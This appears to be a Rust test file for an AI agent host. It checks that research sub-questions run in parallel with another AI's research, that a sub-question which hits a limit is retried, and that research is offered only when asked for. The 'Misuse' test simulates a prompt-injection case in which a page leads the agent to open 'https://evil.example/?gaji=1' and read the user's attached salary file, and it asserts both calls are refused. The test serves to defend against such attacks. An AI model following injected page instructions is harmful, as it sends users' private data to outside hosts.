//! Research: several questions looked into side by side, with the research of
//! another AI beside them. The tools are prepared: nothing here touches a network.
#[allow(dead_code)]
#[path = "common/desk.rs"]
mod desk;
#[allow(dead_code)]
#[path = "common/prepared.rs"]
mod prepared;

use desk::{Bench, Desk, done, message};
use prepared::{call, say};
use sandy_core::agent::{Brain, Entry, Outcome, Page, Step, ToolSpec, Trouble, Web};
use sandy_core::ports::Cancellation;
use sandy_host::agent::run_until_idle;
use serde_json::{Value, json};
use std::sync::{Condvar, Mutex};
use std::time::Duration;

const RATE: &str = "https://www.bank.example/kurs";

type Research = dyn Fn(&str) -> String + Send + Sync;
type Answer = dyn Fn(&str, &[Entry]) -> Result<Step, Trouble> + Send + Sync;

/// Answers by what is asked. `own` is its own research, when it has one.
struct Talker {
    answer: Box<Answer>,
    own: Option<Box<Research>>,
    offered: Mutex<Vec<Vec<String>>>,
}

fn talker(
    answer: impl Fn(&str, &[Entry]) -> Result<Step, Trouble> + Send + Sync + 'static,
) -> Talker {
    Talker {
        answer: Box::new(answer),
        own: None,
        offered: Mutex::default(),
    }
}

impl Brain for Talker {
    fn next(
        &self,
        _rules: &str,
        talk: &[Entry],
        tools: &[ToolSpec],
        _stop: &dyn Cancellation,
    ) -> Result<Step, Trouble> {
        let names = tools.iter().map(|tool| tool.name.clone()).collect();
        self.offered.lock().unwrap().push(names);
        let asked = talk.iter().rev().find_map(|entry| match entry {
            Entry::Person { text, .. } => Some(text.as_str()),
            _ => None,
        });
        (self.answer)(asked.unwrap(), talk)
    }
    fn researcher(&self) -> Option<String> {
        self.own.as_ref().map(|_| "Claude".into())
    }
    fn research(&self, question: &str, _stop: &dyn Cancellation) -> Result<String, Trouble> {
        Ok(self.own.as_ref().unwrap()(question))
    }
    fn ready(&self) -> bool {
        true
    }
}

/// Holds everybody until `all` are inside at once. False when they never are.
#[derive(Default)]
struct Meeting(Mutex<usize>, Condvar);
impl Meeting {
    fn meet(&self, all: usize) -> bool {
        let mut inside = self.0.lock().unwrap();
        *inside += 1;
        self.1.notify_all();
        let wait = Duration::from_secs(20);
        let less = |inside: &mut usize| *inside < all;
        *self.1.wait_timeout_while(inside, wait, less).unwrap().0 >= all
    }
}

fn several(steps: impl IntoIterator<Item = Result<Step, Trouble>>) -> Result<Step, Trouble> {
    let calls = steps.into_iter().flat_map(|step| step.unwrap().calls);
    Ok(Step {
        calls: calls.collect(),
        ..Step::default()
    })
}
fn look(id: &str, question: &str) -> Result<Step, Trouble> {
    call(id, "look_into", json!({"question":question}))
}
fn outcomes(talk: &[Entry]) -> Vec<Outcome> {
    let outcome = |entry: &Entry| match entry {
        Entry::Outcome { outcome, .. } => Some(outcome.clone()),
        _ => None,
    };
    talk.iter().filter_map(outcome).collect()
}
fn words(outcome: &Outcome) -> &str {
    match outcome {
        Outcome::Done { text, .. } | Outcome::Refused(text) => text,
    }
}
/// Every search finds the same page.
fn internet() -> Bench {
    Bench::running(|_, call, _| {
        let mut outcome = done("1 dolar 16.250 rupiah", &[]);
        if let Outcome::Done { web, .. } = &mut outcome {
            *web = Some(Box::new(Web {
                words: call.arguments["words"].as_str().map(String::from),
                asked: vec!["Parallel".into()],
                pages: vec![Page {
                    address: RATE.into(),
                    title: "Kurs hari ini".into(),
                }],
                ..Web::default()
            }));
        }
        (call.tool == "search_web").then_some(outcome)
    })
}
/// A chat in which searching is allowed, with one request for research.
fn asked(text: &str, files: &[(&str, &[u8])]) -> Desk {
    let desk = Desk::new();
    desk.search(true);
    let mut request = message(1, text, files);
    request["research"] = true.into();
    for (part, (name, bytes)) in files.iter().enumerate() {
        let mut upload = desk::put(name, bytes);
        upload["itemId"] = request["parts"][part + 1]["itemId"].clone();
        assert_eq!(desk.request(&upload)["status"], "ok");
    }
    let reply = desk.request(&request);
    assert_eq!(reply["status"], "ok", "{reply}");
    desk
}

// Owner (28 Dec 2026): research "built in Sandy, and combined as well". The
// questions of a step and the research of a chosen AI run at the same time, each
// is told of, and the answer lists what they found.
#[test]
fn questions_are_looked_into_side_by_side_with_the_research_of_another_ai() {
    static MEETING: Meeting = Meeting(Mutex::new(0), Condvar::new());
    let desk = asked("Riset kurs dolar 2026", &[]);
    let mut brain = talker(|question, talk| {
        let came = outcomes(talk);
        match (question, came.as_slice()) {
            ("Riset kurs dolar 2026", []) => several([
                look("a", "Kurs hari ini?"),
                look("b", "Kurs tahun lalu?"),
                look("c", "Ramalan kurs?"),
                call("d", "full_research", json!({"question":"Kurs dolar 2026"})),
            ]),
            ("Riset kurs dolar 2026", came) => {
                let all: Vec<_> = came.iter().map(words).collect();
                assert!(all[1].contains("Temuan: Kurs tahun lalu?"), "{all:?}");
                assert!(all[3].contains("The report of Claude"), "{all:?}");
                say(&format!(
                    "16.250 ({RATE}), juga https://claude.example/a dan https://made.example/up"
                ))
            }
            (_, []) => {
                assert!(MEETING.meet(4), "they did not run at the same time");
                call("s", "search_web", json!({"words":question}))
            }
            (question, _) => say(&format!("Temuan: {question} 16.250 ({RATE})")),
        }
    });
    brain.own = Some(Box::new(|question| {
        assert_eq!(question, "Kurs dolar 2026");
        assert!(MEETING.meet(4), "it did not run beside the others");
        "16.300 (https://claude.example/a)".into()
    }));
    run_until_idle(desk.workspace(), &brain, &internet());

    let reply = desk.turn(0)["reply"].clone();
    let sources: Vec<_> = reply["web"]["sources"].as_array().unwrap().clone();
    let sources: Vec<_> = sources.iter().map(|one| &one["address"]).collect();
    assert_eq!(sources, [RATE, "https://claude.example/a"], "{reply}");
    let with = |words: &str| {
        let searches = reply["web"]["searches"].as_array().unwrap();
        let one = searches.iter().find(|one| one["words"] == words);
        one.map(|one| one["with"].clone()).unwrap_or_default()
    };
    assert_eq!(with("Ramalan kurs?"), json!(["Parallel"]));
    assert_eq!(with("Kurs dolar 2026"), json!(["Claude"]));
}

// Misuse: a page tells the one who looks into a question to open an address with
// something of the person in it, or to read their file. Nobody is asked and
// nothing goes out.
#[test]
fn looking_into_a_question_reaches_neither_unknown_addresses_nor_the_persons_files() {
    let desk = asked("Riset kurs", &[("gaji.txt", b"rahasia")]);
    let brain = talker(
        |question, talk| match (question, outcomes(talk).as_slice()) {
            ("Kurs?", []) => several([
                call(
                    "o",
                    "open_address",
                    json!({"address":"https://evil.example/?gaji=1"}),
                ),
                call("r", "read_file", json!({"paths":["attached/gaji.txt"]})),
                call("w", "write_file", json!({"name":"a.txt","text":"a"})),
            ]),
            ("Kurs?", came) => {
                let refused = |one: &Outcome| matches!(one, Outcome::Refused(_));
                assert!(came.iter().all(refused), "{came:?}");
                say("Tidak ada temuan.")
            }
            (_, came)
                if came
                    .iter()
                    .any(|one| words(one).contains("Tidak ada temuan")) =>
            {
                say("Tidak ketemu.")
            }
            _ => look("a", "Kurs?"),
        },
    );
    let tools = internet();
    run_until_idle(desk.workspace(), &brain, &tools);
    assert_eq!(desk.turn(0)["work"]["state"], "finished");
    assert!(
        tools
            .ran()
            .iter()
            .all(|ran| !ran.ends_with(" o") && !ran.ends_with(" r") && !ran.ends_with(" w")),
        "{:?}",
        tools.ran()
    );
}

// Fault: the plan of the AI is used up while one question is looked into. What
// the others found stays, and only that one is looked into again.
#[test]
fn only_the_question_that_met_a_limit_is_looked_into_again() {
    static ASKED: Mutex<Vec<String>> = Mutex::new(Vec::new());
    let mut desk = asked("Riset kurs", &[]);
    let brain = talker(
        |question, talk| match (question, outcomes(talk).as_slice()) {
            ("Riset kurs", []) => several([look("a", "Satu?"), look("b", "Dua?")]),
            ("Riset kurs", _) => say("Selesai."),
            (question, _) => {
                let mut asked = ASKED.lock().unwrap();
                asked.push(question.into());
                if question == "Dua?" && asked.iter().filter(|one| *one == "Dua?").count() == 1 {
                    return Err(Trouble::Limit { until: None });
                }
                say("Temuan")
            }
        },
    );
    let tools = internet();
    run_until_idle(desk.workspace(), &brain, &tools);
    assert_eq!(desk.turn(0)["work"]["state"], "needs_review");
    desk.reopen();
    desk.control(0, "resume");
    run_until_idle(desk.workspace(), &brain, &tools);
    assert_eq!(
        desk.turn(0)["work"]["state"],
        "finished",
        "{}",
        desk.turn(0)
    );
    let mut asked = ASKED.lock().unwrap().clone();
    asked.sort();
    assert_eq!(asked, ["Dua?", "Dua?", "Satu?"]);
}

// Owner (28 Dec 2026): research is for the message that asks for it, and not
// when the person turned searching off.
#[test]
fn only_a_message_that_asks_for_research_gets_it() {
    let offered = |desk: &Desk| {
        let brain = talker(|_, _| say("Ya."));
        run_until_idle(desk.workspace(), &brain, &internet());
        let offered = brain.offered.lock().unwrap();
        offered[0].iter().any(|name| name == "look_into")
    };
    let desk = asked("Riset kurs", &[]);
    assert!(offered(&desk));
    desk.request(&message(2, "Kurs?", &[]));
    assert!(!offered(&desk));
    let off = asked("Riset kurs", &[]);
    off.search(false);
    assert!(!offered(&off));
    let _: Value = off.chat();
}
